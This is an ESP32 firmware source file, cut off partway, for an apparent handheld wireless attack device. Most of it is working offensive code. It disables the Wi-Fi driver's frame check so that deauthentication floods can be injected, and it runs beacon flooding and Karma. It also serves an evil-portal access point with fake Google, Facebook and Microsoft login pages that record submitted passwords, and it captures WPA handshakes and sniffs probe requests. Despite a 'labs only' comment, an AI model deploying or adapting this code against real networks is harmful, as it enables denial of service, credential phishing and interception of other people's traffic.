#include "gt.h"
#include <vector>
#include <WiFi.h>
#include <WebServer.h>
#include <DNSServer.h>
#include <BLE.h>
#include <RadioLib.h>
#include <SPI.h>
#include "esp_wifi.h"
#include "esp_sleep.h"

// El IDF valida los frames crudos en esp_wifi_80211_tx y rechaza deauth/disassoc.
// Este override (símbolo débil) desactiva ese chequeo y permite la inyección.
extern "C" int ieee80211_raw_frame_sanity_check(int32_t arg, int32_t arg2, int32_t arg3) {
  return 0;
}

// ===================== Estado =====================
volatile int g_gpsFix = 0, g_gpsSats = 0;
String g_latStr = "---", g_lonStr = "---", g_utcStr = "--:--:--";
String g_mode = "idle";
volatile bool g_bleConnected = false;

// ===================== GNSS =====================
static HardwareSerial GPS(1);
static char nmeaBuf[120]; static int nmeaLen = 0;
static bool nmeaStream = false;

static void nmeaField(const char* s, int idx, char* out, int outsz) {
  int f = 0, j = 0; out[0] = 0;
  for (int i = 0; s[i]; i++) {
    if (s[i] == ',') { f++; if (f > idx) break; continue; }
    if (f == idx && j < outsz - 1) out[j++] = s[i];
  }
  out[j] = 0;
}
static void nmeaParse(const char* s) {
  if (strstr(s, "GGA")) {
    char q[8], sat[8], t[16], la[16], laH[4], lo[16], loH[4];
    nmeaField(s, 6, q, sizeof q);   g_gpsFix = atoi(q);
    nmeaField(s, 7, sat, sizeof sat); g_gpsSats = atoi(sat);
    nmeaField(s, 1, t, sizeof t);
    if (strlen(t) >= 6) { char b[12]; snprintf(b, sizeof b, "%c%c:%c%c:%c%c", t[0],t[1],t[2],t[3],t[4],t[5]); g_utcStr = b; }
    nmeaField(s, 2, la, sizeof la); nmeaField(s, 3, laH, sizeof laH);
    nmeaField(s, 4, lo, sizeof lo); nmeaField(s, 5, loH, sizeof loH);
    if (strlen(la) > 2) g_latStr = String(la) + laH;
    if (strlen(lo) > 2) g_lonStr = String(lo) + loH;
  }
}
void gps_feed() {
  // Presupuesto de bytes por tick: el GPS a 115200 llega más rápido de lo que
  // emit() escribe (TFT lento). Sin tope, el while nunca termina y el loop
  // queda bloqueado (no corre handleButton ni dispatch -> no se puede salir).
  int budget = 400;
  while (GPS.available() && budget-- > 0) {
    char c = GPS.read();
    if (c == '\n' || c == '\r') {
      if (nmeaLen > 5) { nmeaBuf[nmeaLen] = 0; nmeaParse(nmeaBuf);
        if (nmeaStream) emit(String("NMEA|") + nmeaBuf); }
      nmeaLen = 0;
    } else if (nmeaLen < (int)sizeof(nmeaBuf) - 1) nmeaBuf[nmeaLen++] = c;
  }
}

// ===================== LoRa SX1262 =====================
static SPIClass loraSPI(FSPI);
static SX1262 radio = new Module(LORA_NSS, LORA_DIO1, LORA_RST, LORA_BUSY, loraSPI);
static bool loraOk = false, loraSniff = false, meshActive = false;
static float loraFreqMHz = 915.0;
static volatile bool loraRxFlag = false;
static void IRAM_ATTR onLoraDio() { loraRxFlag = true; }

// ---- AES-128 compacto (sólo encrypt block; usado para CTR de Meshtastic) ----
static const uint8_t AES_SBOX[256] = {
  0x63,0x7c,0x77,0x7b,0xf2,0x6b,0x6f,0xc5,0x30,0x01,0x67,0x2b,0xfe,0xd7,0xab,0x76,
  0xca,0x82,0xc9,0x7d,0xfa,0x59,0x47,0xf0,0xad,0xd4,0xa2,0xaf,0x9c,0xa4,0x72,0xc0,
  0xb7,0xfd,0x93,0x26,0x36,0x3f,0xf7,0xcc,0x34,0xa5,0xe5,0xf1,0x71,0xd8,0x31,0x15,
  0x04,0xc7,0x23,0xc3,0x18,0x96,0x05,0x9a,0x07,0x12,0x80,0xe2,0xeb,0x27,0xb2,0x75,
  0x09,0x83,0x2c,0x1a,0x1b,0x6e,0x5a,0xa0,0x52,0x3b,0xd6,0xb3,0x29,0xe3,0x2f,0x84,
  0x53,0xd1,0x00,0xed,0x20,0xfc,0xb1,0x5b,0x6a,0xcb,0xbe,0x39,0x4a,0x4c,0x58,0xcf,
  0xd0,0xef,0xaa,0xfb,0x43,0x4d,0x33,0x85,0x45,0xf9,0x02,0x7f,0x50,0x3c,0x9f,0xa8,
  0x51,0xa3,0x40,0x8f,0x92,0x9d,0x38,0xf5,0xbc,0xb6,0xda,0x21,0x10,0xff,0xf3,0xd2,
  0xcd,0x0c,0x13,0xec,0x5f,0x97,0x44,0x17,0xc4,0xa7,0x7e,0x3d,0x64,0x5d,0x19,0x73,
  0x60,0x81,0x4f,0xdc,0x22,0x2a,0x90,0x88,0x46,0xee,0xb8,0x14,0xde,0x5e,0x0b,0xdb,
  0xe0,0x32,0x3a,0x0a,0x49,0x06,0x24,0x5c,0xc2,0xd3,0xac,0x62,0x91,0x95,0xe4,0x79,
  0xe7,0xc8,0x37,0x6d,0x8d,0xd5,0x4e,0xa9,0x6c,0x56,0xf4,0xea,0x65,0x7a,0xae,0x08,
  0xba,0x78,0x25,0x2e,0x1c,0xa6,0xb4,0xc6,0xe8,0xdd,0x74,0x1f,0x4b,0xbd,0x8b,0x8a,
  0x70,0x3e,0xb5,0x66,0x48,0x03,0xf6,0x0e,0x61,0x35,0x57,0xb9,0x86,0xc1,0x1d,0x9e,
  0xe1,0xf8,0x98,0x11,0x69,0xd9,0x8e,0x94,0x9b,0x1e,0x87,0xe9,0xce,0x55,0x28,0xdf,
  0x8c,0xa1,0x89,0x0d,0xbf,0xe6,0x42,0x68,0x41,0x99,0x2d,0x0f,0xb0,0x54,0xbb,0x16 };
static const uint8_t AES_RCON[11] = {0x00,0x01,0x02,0x04,0x08,0x10,0x20,0x40,0x80,0x1b,0x36};

static void aesExpandKey(const uint8_t* key, uint8_t* rk) {   // rk[176]
  memcpy(rk, key, 16);
  for (int i = 16; i < 176; i += 4) {
    uint8_t t[4] = { rk[i-4], rk[i-3], rk[i-2], rk[i-1] };
    if (i % 16 == 0) {
      uint8_t tmp = t[0];
      t[0] = AES_SBOX[t[1]] ^ AES_RCON[i/16]; t[1] = AES_SBOX[t[2]];
      t[2] = AES_SBOX[t[3]]; t[3] = AES_SBOX[tmp];
    }
    for (int j = 0; j < 4; j++) rk[i+j] = rk[i-16+j] ^ t[j];
  }
}
static inline uint8_t aesXtime(uint8_t x) { return (uint8_t)((x << 1) ^ ((x >> 7) * 0x1b)); }
static void aesShiftRows(uint8_t* s) {
  uint8_t t, u;
  t = s[1]; s[1] = s[5]; s[5] = s[9]; s[9] = s[13]; s[13] = t;
  t = s[2]; u = s[6]; s[2] = s[10]; s[6] = s[14]; s[10] = t; s[14] = u;
  t = s[15]; s[15] = s[11]; s[11] = s[7]; s[7] = s[3]; s[3] = t;
}
static void aesEncBlock(const uint8_t* rk, uint8_t* s) {
  for (int i = 0; i < 16; i++) s[i] ^= rk[i];
  for (int round = 1; round < 10; round++) {
    for (int i = 0; i < 16; i++) s[i] = AES_SBOX[s[i]];
    aesShiftRows(s);
    for (int c = 0; c < 4; c++) {
      uint8_t* col = s + 4*c;
      uint8_t a0 = col[0], a1 = col[1], a2 = col[2], a3 = col[3];
      uint8_t h = a0 ^ a1 ^ a2 ^ a3;
      col[0] ^= h ^ aesXtime(a0 ^ a1); col[1] ^= h ^ aesXtime(a1 ^ a2);
      col[2] ^= h ^ aesXtime(a2 ^ a3); col[3] ^= h ^ aesXtime(a3 ^ a0);
    }
    for (int i = 0; i < 16; i++) s[i] ^= rk[round*16 + i];
  }
  for (int i = 0; i < 16; i++) s[i] = AES_SBOX[s[i]];
  aesShiftRows(s);
  for (int i = 0; i < 16; i++) s[i] ^= rk[160 + i];
}

// ---- Meshtastic: clave AES-128 por defecto del canal "LongFast" (PSK por defecto) ----
static const uint8_t MESH_DEFAULT_KEY[16] = {
  0xd4,0xf1,0xbb,0x3a,0x20,0x29,0x07,0x59,0xf0,0xbc,0xff,0xab,0xcf,0x4e,0x69,0x01 };

static inline uint32_t u32le(const uint8_t* p) {
  return (uint32_t)p[0] | ((uint32_t)p[1] << 8) | ((uint32_t)p[2] << 16) | ((uint32_t)p[3] << 24);
}

// Configura el módem a los parámetros estándar de Meshtastic (preset LongFast).
static void meshRadioConfig() {
  radio.setBandwidth(250.0);
  radio.setSpreadingFactor(11);
  radio.setCodingRate(5);       // 4/5
  radio.setSyncWord(0x2b);      // sync word de Meshtastic
  radio.setPreambleLength(16);
  radio.setCRC(true);
}

// Descifra payload (AES-128-CTR) in-place y parsea el protobuf Data (portnum + payload).
static void meshDecodeAndEmit(uint8_t* d, int len, float rssi, float snr) {
  if (len < 16) { return; }
  uint32_t to = u32le(d), from = u32le(d + 4), id = u32le(d + 8);
  uint8_t flags = d[12], chHash = d[13];
  uint8_t hop = flags & 0x07;
  int plen = len - 16; uint8_t* enc = d + 16;
  // nonce: [id(4) LE][0(4)][from(4) LE][0(4)]
  uint8_t nonce[16]; memset(nonce, 0, 16);
  memcpy(nonce, &id, 4); memcpy(nonce + 8, &from, 4);
  uint8_t dec[240]; if (plen > (int)sizeof dec) plen = sizeof dec;
  uint8_t rk[176]; aesExpandKey(MESH_DEFAULT_KEY, rk);
  uint8_t ctr[16]; memcpy(ctr, nonce, 16);
  for (int off = 0; off < plen; off += 16) {         // AES-128-CTR (contador big-endian, como mbedtls)
    uint8_t ks[16]; memcpy(ks, ctr, 16); aesEncBlock(rk, ks);
    for (int j = 0; j < 16 && off + j < plen; j++) dec[off + j] = enc[off + j] ^ ks[j];
    for (int k = 15; k >= 0; k--) { if (++ctr[k]) break; }
  }
  // protobuf Data: field1=portnum(varint), field2=payload(bytes)
  int i = 0, port = -1; const uint8_t* pl = nullptr; int pll = 0;
  while (i < plen) {
    uint8_t tag = dec[i++]; int field = tag >> 3, wt = tag & 7;
    if (wt == 0) { uint32_t v = 0; int sh = 0; while (i < plen && (dec[i] & 0x80)) { v |= (uint32_t)(dec[i++] & 0x7f) << sh; sh += 7; } if (i < plen) v |= (uint32_t)(dec[i++] & 0x7f) << sh; if (field == 1) port = v; }
    else if (wt == 2) { int l = 0, sh = 0; while (i < plen && (dec[i] & 0x80)) { l |= (dec[i++] & 0x7f) << sh; sh += 7; } if (i < plen) l |= (dec[i++] & 0x7f) << sh; if (field == 2) { pl = dec + i; pll = l; } i += l; }
    else if (wt == 5) i += 4; else if (wt == 1) i += 8; else break;
  }
  bool ok = (port >= 0);                      // descifró a un protobuf válido = canal por defecto
  if (ok && port == 1 && pl) {                // TEXT_MESSAGE_APP
    String t; for (int k = 0; k < pll && k < 200; k++) t += (char)pl[k];
    emitf("MESH|%08X->%08X|id=%08X|hop=%d|ch=%02X|TEXT|%.0f/%.1f|%s", from, to, id, hop, chHash, rssi, snr, t.c_str());
  } else if (ok) {
    emitf("MESH|%08X->%08X|id=%08X|hop=%d|ch=%02X|port=%d|%.0f/%.1f", from, to, id, hop, chHash, port, rssi, snr);
  } else {
    emitf("MESH|%08X->%08X|id=%08X|hop=%d|ch=%02X|cifrado(otra-clave)|%.0f/%.1f", from, to, id, hop, chHash, rssi, snr);
  }
}

static void loraInit() {
  loraSPI.begin(LORA_SCK, LORA_MISO, LORA_MOSI, LORA_NSS);
  ConfigLoRa_t cfg;
  cfg.frequency = (uint32_t)(loraFreqMHz * 1000000UL);
  cfg.bandwidth = 125000;
  cfg.spreadingFactor = 9;
  cfg.codingRate = 7;
  int st = radio.begin(cfg);
  loraOk = (st == RADIOLIB_ERR_NONE);
  if (loraOk) radio.setDio2AsRfSwitch(true);
}

// ===================== WiFi ofensivo =====================
static std::vector<String> allowlist;   // BSSIDs permitidos para deauth (sesión)
static bool deauthActive = false; static uint8_t deauthBssid[6]; static int deauthCh = 1;
static bool beaconActive = false; static std::vector<String> beaconSsids;
// Karma/PineAP: guarda el SSID pedido + la MAC del cliente que lo pidió.
struct KarmaEnt { String ssid; char mac[18]; };
static bool karmaActive = false; static std::vector<KarmaEnt> karmaList;
static bool floodActive = false;   // beacon flood con SSIDs aleatorios

static bool parseBssid(const String& s, uint8_t* out) {
  int v[6];
  if (sscanf(s.c_str(), "%x:%x:%x:%x:%x:%x", &v[0],&v[1],&v[2],&v[3],&v[4],&v[5]) != 6) return false;
  for (int i = 0; i < 6; i++) out[i] = (uint8_t)v[i];
  return true;
}
static bool inAllowlist(const String& bssidUp) {
  for (auto& b : allowlist) if (b == bssidUp) return true;
  return false;
}

// frame deauth 802.11 (26 bytes)
static uint8_t deauthFrame[26] = {
  0xC0,0x00, 0x00,0x00,
  0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,      // dest: broadcast
  0,0,0,0,0,0,                        // src (bssid)
  0,0,0,0,0,0,                        // bssid
  0x00,0x00, 0x07,0x00 };             // seq, reason=7

static void sendDeauthBurst() {
  memcpy(deauthFrame + 10, deauthBssid, 6);
  memcpy(deauthFrame + 16, deauthBssid, 6);
  esp_wifi_set_channel(deauthCh, WIFI_SECOND_CHAN_NONE);
  esp_err_t e = ESP_OK;
  for (int i = 0; i < 5; i++) e = esp_wifi_80211_tx(WIFI_IF_STA, deauthFrame, sizeof deauthFrame, false);
  static uint32_t dbg = 0;
  if (millis() - dbg > 1000) { dbg = millis(); emitf("DEAUTH|tx=%s", esp_err_to_name(e)); }
}

static void sendBeacon(const String& ssid, int ch) {
  uint8_t pkt[128] = {
    0x80,0x00, 0x00,0x00, 0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,
    0xDE,0xAD,0xBE,0xEF,0x00,0x01, 0xDE,0xAD,0xBE,0xEF,0x00,0x01,
    0x00,0x00, 0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00, 0x64,0x00, 0x01,0x04, 0x00 };
  int sl = ssid.length(); if (sl > 32) sl = 32;
  pkt[37] = sl; memcpy(pkt + 38, ssid.c_str(), sl);
  int p = 38 + sl;
  uint8_t rates[] = {0x01,0x08,0x82,0x84,0x8b,0x96,0x24,0x30,0x48,0x6c};
  memcpy(pkt + p, rates, sizeof rates); p += sizeof rates;
  uint8_t ds[] = {0x03,0x01,(uint8_t)ch}; memcpy(pkt + p, ds, 3); p += 3;
  pkt[10] = pkt[16] = 0xDE; pkt[15] = pkt[21] = (uint8_t)random(256);
  esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
  esp_wifi_80211_tx(WIFI_IF_STA, pkt, p, false);
}

// ===================== WiFi Sniffer / Pineapple recon =====================
// Promiscuo: cuenta frames, cosecha probe requests (qué redes buscan los
// dispositivos) y detecta EAPOL (handshake/PMKID). Base estilo WiFi Pineapple.
static bool wifiSniff = false; static uint32_t sniffLast = 0, sniffHopLast = 0;
static int sniffCh = 0;            // 0 = hop 1/6/11; >0 = canal fijo
static int sniffHopIdx = 0;
static volatile uint32_t snMgmt = 0, snData = 0, snCtrl = 0, snBeacon = 0, snProbe = 0, snEapol = 0;
struct ProbeEvt { uint8_t mac[6]; char ssid[33]; int8_t rssi; };
#define PROBE_RING 16
static volatile ProbeEvt probeRing[PROBE_RING];
static volatile uint8_t probeHead = 0; static uint8_t probeTail = 0;
// Estaciones (clientes) vistas: qué cliente habla con qué AP (estilo Marauder)
struct StaEvt { uint8_t cli[6]; uint8_t bssid[6]; int8_t rssi; };
#define STA_RING 24
static volatile StaEvt staRing[STA_RING];
static volatile uint8_t staHead = 0; static uint8_t staTail = 0;
static volatile uint32_t snSta = 0;
// SSID revelados de APs ocultos (probe response / assoc / reassoc request)
struct RevealEvt { uint8_t bssid[6]; char ssid[33]; int8_t rssi; };
#define REVEAL_RING 16
static volatile RevealEvt revRing[REVEAL_RING];
static volatile uint8_t revHead = 0; static uint8_t revTail = 0;

// Guarda un (bssid, ssid) revelado en el ring. ssidOff/bssidOff = offsets en el frame.
static void IRAM_ATTR pushReveal(const uint8_t* d, int len, int ssidOff, int bssidOff, int8_t rssi) {
  if (ssidOff + 2 > len || d[ssidOff] != 0) return;      // debe arrancar con tag SSID
  int sl = d[ssidOff + 1]; if (sl <= 0 || sl > 32) return;
  if (ssidOff + 2 + sl > len) return;
  uint8_t h = revHead;
  for (int i = 0; i < 6; i++) revRing[h].bssid[i] = d[bssidOff + i];
  for (int i = 0; i < sl; i++) revRing[h].ssid[i] = d[ssidOff + 2 + i];
  revRing[h].ssid[sl] = 0;
  revRing[h].rssi = rssi;
  revHead = (h + 1) % REVEAL_RING;
}

static void IRAM_ATTR snifferCb(void* buf, wifi_promiscuous_pkt_type_t type) {
  const wifi_promiscuous_pkt_t* p = (const wifi_promiscuous_pkt_t*)buf;
  const uint8_t* d = p->payload;
  int len = p->rx_ctrl.sig_len;
  if (len < 24) return;
  uint8_t ft = (d[0] >> 2) & 3, fs = (d[0] >> 4) & 0xF;
  if (ft == 0) {                              // management
    snMgmt++;
    if (fs == 8) snBeacon++;
    if (fs == 4) {                            // probe request → cosechar
      snProbe++;
      if (len >= 26 && d[24] == 0) {          // tag SSID
        int sl = d[25]; if (sl > 32) sl = 32;
        if (26 + sl <= len) {
          uint8_t h = probeHead;
          for (int i = 0; i < 6; i++) probeRing[h].mac[i] = d[10 + i];  // addr2 = cliente
          for (int i = 0; i < sl; i++) probeRing[h].ssid[i] = d[26 + i];
          probeRing[h].ssid[sl] = 0;
          probeRing[h].rssi = p->rx_ctrl.rssi;
          probeHead = (h + 1) % PROBE_RING;
        }
      }
    }
    // revelar SSID de APs ocultos: probe response (5), assoc (0), reassoc (2)
    else if (fs == 5) pushReveal(d, len, 36, 16, p->rx_ctrl.rssi);   // bssid=addr3
    else if (fs == 0) pushReveal(d, len, 28, 4,  p->rx_ctrl.rssi);   // bssid=addr1 (AP)
    else if (fs == 2) pushReveal(d, len, 34, 4,  p->rx_ctrl.rssi);
  } else if (ft == 1) snCtrl++;
  else if (ft == 2) {                         // data → EAPOL + estaciones
    snData++;
    int lim = len - 1; if (lim > 64) lim = 64;
    for (int i = 24; i < lim; i++) {
      if (d[i] == 0x88 && d[i + 1] == 0x8E) { snEapol++; break; }
    }
    // cliente ↔ AP según ToDS/FromDS
    uint8_t tods = d[1] & 0x01, fromds = d[1] & 0x02;
    const uint8_t *cli = nullptr, *bss = nullptr;
    if (tods && !fromds)      { cli = d + 10; bss = d + 4; }
    else if (!tods && fromds) { cli = d + 4;  bss = d + 10; }
    else if (!tods && !fromds){ cli = d + 10; bss = d + 16; }
    if (cli && !(cli[0] & 0x01) && !(bss[0] & 0x01)) {   // descartar multicast/broadcast
      uint8_t h = staHead;
      for (int i = 0; i < 6; i++) { staRing[h].cli[i] = cli[i]; staRing[h].bssid[i] = bss[i]; }
      staRing[h].rssi = p->rx_ctrl.rssi;
      staHead = (h + 1) % STA_RING; snSta++;
    }
  }
}

static void startSniffer(int ch) {
  esp_wifi_set_promiscuous(false);
  snMgmt = snData = snCtrl = snBeacon = snProbe = snEapol = snSta = 0;
  probeHead = probeTail = 0; staHead = staTail = 0;
  esp_wifi_set_promiscuous_rx_cb(&snifferCb);
  esp_wifi_set_promiscuous(true);
  sniffCh = ch;
  int c = ch > 0 ? ch : 1;
  esp_wifi_set_channel(c, WIFI_SECOND_CHAN_NONE);
  wifiSniff = true; g_mode = "wifi.sniff";
}
static void stopSniffer() {
  wifiSniff = false;
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(NULL);
  if (!g_mode.startsWith("deauth") && !g_mode.startsWith("beacon")) g_mode = "idle";
}

// ===================== Evil Portal / Rogue AP (estilo Pineapple) =====================
// SoftAP + DNS catch-all + captive portal que captura lo que se envía en el form.
// SOLO para labs sobre equipo/red propios.
static bool portalActive = false;
static WebServer* portalSrv = nullptr;
static DNSServer* portalDns = nullptr;
static String portalSsid = "Free-WiFi";
static uint32_t portalClients = 0, portalCaptures = 0;

#define PORTAL_HEAD \
  "<!doctype html><html lang=es><head><meta charset='utf-8'>" \
  "<meta name=viewport content='width=device-width,initial-scale=1'>"

// Plantillas de portal cautivo (lab). Todas postean user/pass a /login.
static const char* PORTAL_TEMPLATES[] = {
  // 0 - Generico WiFi
  PORTAL_HEAD "<title>WiFi</title><style>body{font-family:system-ui,sans-serif;background:#f0f2f5;margin:0}"
  ".c{max-width:360px;margin:40px auto;background:#fff;padding:24px;border-radius:12px;box-shadow:0 2px 10px #0002}"
  "h2{margin:.2em 0}input{width:100%;padding:12px;margin:8px 0;border:1px solid #ccc;border-radius:8px;box-sizing:border-box}"
  "button{width:100%;padding:12px;background:#1a73e8;color:#fff;border:0;border-radius:8px;font-size:16px}</style></head>"
  "<body><div class=c><h2>Conectarse a la red</h2><p>Ingresá tus datos para acceder a Internet.</p>"
  "<form method=POST action=/login><input name=user placeholder='Usuario o email' autocomplete=username>"
  "<input name=pass type=password placeholder='Contraseña' autocomplete=current-password>"
  "<button>Conectar</button></form></div></body></html>",
  // 1 - Google
  PORTAL_HEAD "<title>Iniciar sesión - Cuentas de Google</title><style>*{box-sizing:border-box}"
  "body{font-family:'Google Sans',Roboto,Arial,sans-serif;margin:0;background:#fff;color:#202124}"
  ".c{max-width:400px;margin:0 auto;padding:48px 40px;border:1px solid #dadce0;border-radius:8px;margin-top:40px}"
  ".g{font-size:26px;margin:0 0 6px;text-align:center}"
  ".g b{color:#4285F4}.g i{font-style:normal;color:#EA4335}.g u{text-decoration:none;color:#FBBC05}.g s{text-decoration:none;color:#34A853}"
  "h1{font-size:24px;font-weight:400;text-align:center;margin:12px 0 4px}p{text-align:center;color:#5f6368;margin:0 0 24px}"
  "input{width:100%;padding:13px;margin:6px 0;border:1px solid #dadce0;border-radius:4px;font-size:16px}"
  "button{float:right;margin-top:16px;padding:10px 24px;background:#1a73e8;color:#fff;border:0;border-radius:4px;font-size:14px;font-weight:500}</style></head>"
  "<body><div class=c><div class=g><b>G</b><i>o</i><u>o</u><b>g</b><s>l</s><i>e</i></div>"
  "<h1>Iniciar sesión</h1><p>Utiliza tu cuenta de Google</p>"
  "<form method=POST action=/login><input name=user type=email placeholder='Correo electrónico o teléfono' autocomplete=username>"
  "<input name=pass type=password placeholder='Contraseña' autocomplete=current-password>"
  "<button>Siguiente</button></form></div></body></html>",
  // 2 - Facebook
  PORTAL_HEAD "<title>Facebook - Iniciar sesión</title><style>body{font-family:Helvetica,Arial,sans-serif;margin:0;background:#f0f2f5}"
  ".c{max-width:396px;margin:40px auto;background:#fff;padding:20px;border-radius:8px;box-shadow:0 2px 4px #0003}"
  ".l{color:#1877f2;font-size:40px;font-weight:bold;text-align:center;margin:8px 0 16px}"
  "input{width:100%;padding:14px;margin:6px 0;border:1px solid #dddfe2;border-radius:6px;font-size:17px;box-sizing:border-box}"
  "button{width:100%;padding:12px;background:#1877f2;color:#fff;border:0;border-radius:6px;font-size:20px;font-weight:bold;margin-top:6px}</style></head>"
  "<body><div class=c><div class=l>facebook</div>"
  "<form method=POST action=/login><input name=user placeholder='Correo electrónico o teléfono' autocomplete=username>"
  "<input name=pass type=password placeholder='Contraseña' autocomplete=current-password>"
  "<button>Iniciar sesión</button></form></div></body></html>",
  // 3 - Microsoft
  PORTAL_HEAD "<title>Iniciar sesión en su cuenta</title><style>body{font-family:'Segoe UI',sans-serif;margin:0;background:#f2f2f2}"
  ".c{max-width:440px;margin:60px auto;background:#fff;padding:44px}"
  ".m{display:flex;align-items:center;font-size:15px;margin-bottom:16px}"
  ".q{display:grid;grid-template-columns:10px 10px;grid-gap:2px;margin-right:8px}.q i{width:10px;height:10px;display:block}"
  ".q i:nth-child(1){background:#f25022}.q i:nth-child(2){background:#7fba00}.q i:nth-child(3){background:#00a4ef}.q i:nth-child(4){background:#ffb900}"
  "h1{font-size:24px;font-weight:600;margin:0 0 12px}"
  "input{width:100%;padding:8px 0;margin:6px 0;border:0;border-bottom:1px solid #666;font-size:15px}"
  "button{float:right;margin-top:16px;padding:8px 28px;background:#0067b8;color:#fff;border:0;font-size:15px}</style></head>"
  "<body><div class=c><div class=m><div class=q><i></i><i></i><i></i><i></i></div><b>Microsoft</b></div>"
  "<h1>Iniciar sesión</h1>"
  "<form method=POST action=/login><input name=user type=email placeholder='Correo, teléfono o Skype' autocomplete=username>"
  "<input name=pass type=password placeholder='Contraseña' autocomplete=current-password>"
  "<button>Siguiente</button></form></div></body></html>",
};
static const char* PORTAL_NAMES[] = { "Generico", "Google", "Facebook", "Microsoft" };
static const int PORTAL_TPL_N = 4;
static int portalTpl = 0;

static void portalSendRedirect() {   // 302 a URL ABSOLUTA + no-cache -> dispara el popup de portal cautivo
  portalSrv->sendHeader("Location", "http://192.168.4.1/", true);
  portalSrv->sendHeader("Cache-Control", "no-cache, no-store, must-revalidate");
  portalSrv->sendHeader("Pragma", "no-cache");
  portalSrv->send(302, "text/html",
    "<html><head><meta http-equiv='refresh' content='0;url=http://192.168.4.1/'></head>"
    "<body><a href='http://192.168.4.1/'>Iniciar sesion</a></body></html>");
}
static void portalHandleRoot() { portalClients++;
  portalSrv->sendHeader("Cache-Control", "no-cache, no-store, must-revalidate");
  portalSrv->send(200, "text/html", PORTAL_TEMPLATES[portalTpl]); }
static void portalHandleLogin() {
  String u = portalSrv->arg("user"), p = portalSrv->arg("pass");
  portalCaptures++;
  emitf("PORTAL|user=%s|pass=%s", u.c_str(), p.c_str());
  portalSrv->send(200, "text/html",
    "<!doctype html><html><head><meta charset='utf-8'></head>"
    "<body style='font-family:sans-serif;text-align:center;margin-top:40px'>"
    "<h3>Conectando...</h3><p>Aguarde unos instantes.</p></body></html>");
}
static void startPortal(const String& ssid) {
  portalSsid = ssid.length() ? ssid : "Free-WiFi";
  WiFi.mode(WIFI_AP_STA);
  WiFi.softAP(portalSsid.c_str());    // abierto
  delay(100);
  IPAddress ip = WiFi.softAPIP();
  if (!portalDns) portalDns = new DNSServer();
  portalDns->start(53, "*", ip);      // catch-all
  if (!portalSrv) portalSrv = new WebServer(80);
  portalSrv->on("/", portalHandleRoot);
  portalSrv->on("/login", HTTP_POST, portalHandleLogin);
  portalSrv->onNotFound(portalSendRedirect);   // cualquier URL (incl. probes de conectividad) -> 302 al portal
  portalSrv->begin();
  portalClients = portalCaptures = 0;
  portalActive = true; g_mode = "portal";
}
static void stopPortal() {
  portalActive = false;
  if (portalSrv) { portalSrv->stop(); }
  if (portalDns) { portalDns->stop(); }
  WiFi.softAPdisconnect(true);
  WiFi.mode(WIFI_STA);
  if (g_mode == "portal") g_mode = "idle";
}

// ===================== PCAP streaming por WiFi (captura → celular/Wireshark) =====================
// SoftAP + servidor TCP en :4444. Captura promiscua en un canal y stremea en
// formato pcap (LINKTYPE_IEEE802_11=105). El .pcap se guarda en el cliente (app/PC).
#define PCAP_RING 8192
#define PCAP_MASK (PCAP_RING - 1)
#define PCAP_SNAP 256
static bool pcapActive = false;
static WiFiServer* pcapSrv = nullptr;
static WiFiClient  pcapCli;
static bool pcapHdrSent = false;
static uint8_t pcapBuf[PCAP_RING];
static volatile uint16_t pcapHead = 0, pcapTail = 0;
static volatile uint32_t pcapPkts = 0, pcapDrop = 0;
static uint32_t pcapBytes = 0; static int pcapCh = 1;
static bool pcapEapolOnly = false;            // modo handshake: solo EAPOL + beacons/probe-resp
static volatile uint32_t pcapEapol = 0;       // EAPOL capturados

static inline uint16_t pcapFree() { return (uint16_t)((pcapTail - pcapHead - 1) & PCAP_MASK); }

// Busca la firma SNAP de EAPOL (AA AA 03 00 00 00 88 8E) en los primeros bytes del frame.
static inline bool IRAM_ATTR isEapol(const uint8_t* d, int len) {
  int lim = len - 8; if (lim > 60) lim = 60;
  for (int i = 24; i <= lim; i++) {
    if (d[i] == 0xAA && d[i+1] == 0xAA && d[i+2] == 0x03 &&
        d[i+3] == 0x00 && d[i+4] == 0x00 && d[i+5] == 0x00 &&
        d[i+6] == 0x88 && d[i+7] == 0x8E) return true;
  }
  return false;
}

static void IRAM_ATTR pcapCb(void* buf, wifi_promiscuous_pkt_type_t t) {
  const wifi_promiscuous_pkt_t* p = (const wifi_promiscuous_pkt_t*)buf;
  int len = p->rx_ctrl.sig_len;
  if (len <= 0) return; if (len > PCAP_SNAP) len = PCAP_SNAP;
  if (pcapEapolOnly) {                         // filtrar: solo handshake + contexto de ESSID
    uint8_t fc = p->payload[0];
    uint8_t ftype = (fc >> 2) & 3, fsub = (fc >> 4) & 0xf;
    bool keep = false;
    if (ftype == 0 && (fsub == 8 || fsub == 5)) keep = true;       // beacon / probe-resp
    else if (ftype == 2 && isEapol(p->payload, len)) { keep = true; pcapEapol++; }
    if (!keep) return;
  }
  uint16_t need = 2 + len;
  if (pcapFree() < need) { pcapDrop++; return; }
  uint16_t h = pcapHead;                        // publicar head sólo al final (registro atómico)
  pcapBuf[h] = len & 0xFF;        h = (h + 1) & PCAP_MASK;
  pcapBuf[h] = (len >> 8) & 0xFF; h = (h + 1) & PCAP_MASK;
  for (int i = 0; i < len; i++) { pcapBuf[h] = p->payload[i]; h = (h + 1) & PCAP_MASK; }
  pcapHead = h; pcapPkts++;
}

static void pcapSendGlobalHdr() {
  const uint8_t gh[24] = { 0xd4,0xc3,0xb2,0xa1, 0x02,0x00,0x04,0x00,
    0,0,0,0, 0,0,0,0, 0xff,0xff,0x00,0x00, 0x69,0x00,0x00,0x00 };  // snaplen 65535, net=105
  pcapCli.write(gh, sizeof gh);
}

static void startPcap(int ch) {
  pcapCh = ch > 0 ? ch : 1;
  WiFi.mode(WIFI_AP_STA);
  WiFi.softAP("GhostTracker-PCAP", "ghostcap1234", pcapCh);
  delay(100);
  if (!pcapSrv) pcapSrv = new WiFiServer(4444);
  pcapSrv->begin(); pcapSrv->setNoDelay(true);
  pcapHead = pcapTail = 0; pcapPkts = pcapDrop = pcapBytes = pcapEapol = 0; pcapHdrSent = false;
  esp_wifi_set_promiscuous_rx_cb(&pcapCb);
  esp_wifi_set_promiscuous(true);
  esp_wifi_set_channel(pcapCh, WIFI_SECOND_CHAN_NONE);
  pcapActive = true; g_mode = "pcap";
}
static void stopPcap() {
  pcapActive = false;
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(NULL);
  if (pcapCli) pcapCli.stop();
